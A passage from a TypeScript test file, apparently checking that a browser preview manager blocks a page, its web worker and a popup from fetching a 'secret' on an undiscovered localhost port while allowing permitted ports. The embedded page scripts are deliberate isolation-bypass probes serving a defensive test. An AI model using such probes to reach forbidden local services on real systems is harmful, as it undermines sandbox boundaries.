      if (req.url === "/popup") {
        res.writeHead(200, { "content-type": "text/html" });
        res.end(`<!doctype html><html><body><script>
          Promise.all([
            fetch("http://127.0.0.1:${forbiddenPort}/secret").then((r) => r.text()).catch(() => "popup-forbidden-blocked"),
            fetch("/same").then((r) => r.text()).catch(() => "popup-same-err")
          ]).then((parts) => {
            if (window.opener) window.opener.postMessage("popup:" + parts.join("|"), "*");
          });
        </script></body></html>`);
        return;
      }
      res.writeHead(200, { "content-type": "text/html" });
      res.end(`<!doctype html><html><body style="margin:0">
        <p id="out" style="position:absolute;left:8px;top:8px">pending</p>
        <button id="open-popup" style="position:absolute;left:8px;top:40px;width:140px;height:36px">open</button>
        <button id="try-dynamic" style="position:absolute;left:8px;top:90px;width:140px;height:36px">dynamic</button>
        <p id="dyn" style="position:absolute;left:8px;top:140px">dyn-pending</p>
        <script>
          const parts = {};
          const render = () => {
            document.getElementById("out").textContent =
              [parts.main || "", parts.worker || "", parts.popup || ""].join(" ");
          };
          Promise.all([
            fetch("http://127.0.0.1:${forbiddenPort}/secret").then((r) => r.text()).catch(() => "main-forbidden-blocked"),
            fetch("/same").then((r) => r.text()).catch(() => "main-same-err")
          ]).then((r) => { parts.main = "main:" + r.join("|"); render(); });

          const w = new Worker("/worker.js");
          w.onmessage = (ev) => { parts.worker = "worker:" + ev.data; render(); };

          window.addEventListener("message", (ev) => {
            if (typeof ev.data === "string" && ev.data.startsWith("popup:")) {
              parts.popup = ev.data;
              render();
            }
          });
          document.getElementById("open-popup").onclick = () => {
            window.open("/popup", "p1");
            window.open("http://127.0.0.1:${forbiddenPort}/popup-nav-secret", "p2");
          };
          document.getElementById("try-dynamic").onclick = () => {
            Promise.all([
              fetch("http://127.0.0.1:${dynamicPort}/ok").then((r) => r.text()).catch(() => "dyn-blocked"),
              fetch("http://127.0.0.1:${forbiddenPort}/secret2").then((r) => r.text()).catch(() => "still-blocked")
            ]).then((r) => {
              document.getElementById("dyn").textContent = r.join("|");
            });
          };
        </script>
      </body></html>`);
    });
    await new Promise<void>((resolve) => allowedServer.listen(0, "127.0.0.1", resolve));
    const allowedAddr = allowedServer.address();
    if (!allowedAddr || typeof allowedAddr === "string") throw new Error("no allowed port");
    const allowedPort = allowedAddr.port;

    let discoveredPortsList = [allowedPort];
    const manager = createRunnerPreviewManager({
      env: { ...process.env, CLAWQL_HOME: home },
      frameIntervalMs: 250,
      discoverPorts: async () =>
        discoveredPortsList.map((port) => ({
          port,
          address: "127.0.0.1",
          pid: process.pid,
          cwd: workspace,
          url: `http://127.0.0.1:${port}/`,
        })),
      emitEvent: () => undefined,
      onFrame: () => undefined,
    });

    try {
      await manager.start({ orgId: "org_iso", sessionId: "sess_iso", workspaceRoot: workspace });
      await manager.navigate({
        sessionId: "sess_iso",
        workspaceRoot: workspace,
        url: `http://127.0.0.1:${allowedPort}/`,
      });
      // Click to open popup + forbidden popup navigation
      await manager.input({
        sessionId: "sess_iso",
        workspaceRoot: workspace,
        input: { kind: "click", x: 50, y: 55, frameWidth: 1280, frameHeight: 800 },
      });

      const deadline = Date.now() + 10_000;
      let outHtml = "";
      while (Date.now() < deadline) {
        const cap = await manager.capture({
          sessionId: "sess_iso",
          workspaceRoot: workspace,
          x: 20,
          y: 16,
          frameWidth: 1280,
          frameHeight: 800,
        });
        outHtml = cap.html;
        if (
          outHtml.includes("main:main-forbidden-blocked|ALLOWED_OK") &&
          outHtml.includes("worker:worker-forbidden-blocked|ALLOWED_OK") &&
          outHtml.includes("popup:popup-forbidden-blocked|ALLOWED_OK")
        ) {
          break;
        }
        await new Promise((resolve) => setTimeout(resolve, 100));
      }

      expect(outHtml).toContain("main:main-forbidden-blocked|ALLOWED_OK");
      expect(outHtml).toContain("worker:worker-forbidden-blocked|ALLOWED_OK");
      expect(outHtml).toContain("popup:popup-forbidden-blocked|ALLOWED_OK");
      expect(outHtml).not.toContain("FORBIDDEN_SECRET");
      expect(forbiddenHits).toBe(0);

      // Before dynamicPort is discovered, fetching it MUST also be blocked!
      await manager.input({
        sessionId: "sess_iso",
        workspaceRoot: workspace,
        input: { kind: "click", x: 50, y: 105, frameWidth: 1280, frameHeight: 800 },
      });
      const dynBlockedDeadline = Date.now() + 6_000;
      let dynHtml = "";
      while (Date.now() < dynBlockedDeadline) {
        const cap = await manager.capture({
          sessionId: "sess_iso",
          workspaceRoot: workspace,
          x: 20,
          y: 148,
          frameWidth: 1280,
          frameHeight: 800,
        });
        dynHtml = cap.html;
        if (dynHtml.includes("dyn-blocked|still-blocked")) break;
        await new Promise((resolve) => setTimeout(resolve, 80));
      }
      expect(dynHtml).toContain("dyn-blocked|still-blocked");
      expect(dynamicHits).toBe(0);

      // Now dynamically discover `dynamicPort` for this worktree and sync via status()!
      discoveredPortsList = [allowedPort, dynamicPort];
      await manager.status({ sessionId: "sess_iso", workspaceRoot: workspace });

      await manager.input({
        sessionId: "sess_iso",
        workspaceRoot: workspace,
        input: { kind: "click", x: 50, y: 105, frameWidth: 1280, frameHeight: 800 },
      });
      const dynAllowedDeadline = Date.now() + 6_000;
      while (Date.now() < dynAllowedDeadline) {
        const cap = await manager.capture({
          sessionId: "sess_iso",
          workspaceRoot: workspace,
          x: 20,
          y: 148,
          frameWidth: 1280,
          frameHeight: 800,
        });
        dynHtml = cap.html;
        if (dynHtml.includes("DYNAMIC_PORT_OK|still-blocked")) break;
        await new Promise((resolve) => setTimeout(resolve, 80));
      }
      expect(dynHtml).toContain("DYNAMIC_PORT_OK|still-blocked");
      expect(dynamicHits).toBeGreaterThanOrEqual(1);
      expect(forbiddenHits).toBe(0);
    } finally {
      await manager.closeAll("cleanup");
      await Promise.all([
        new Promise<void>((resolve, reject) =>
          allowedServer.close((err) => (err ? reject(err) : resolve()))
        ),
        new Promise<void>((resolve, reject) =>
          forbiddenServer.close((err) => (err ? reject(err) : resolve()))
        ),
        new Promise<void>((resolve, reject) =>
          dynamicServer.close((err) => (err ? reject(err) : resolve()))
        ),
      ]);
      await rm(home, { recursive: true, force: true });
    }
  }, 40_000);
});
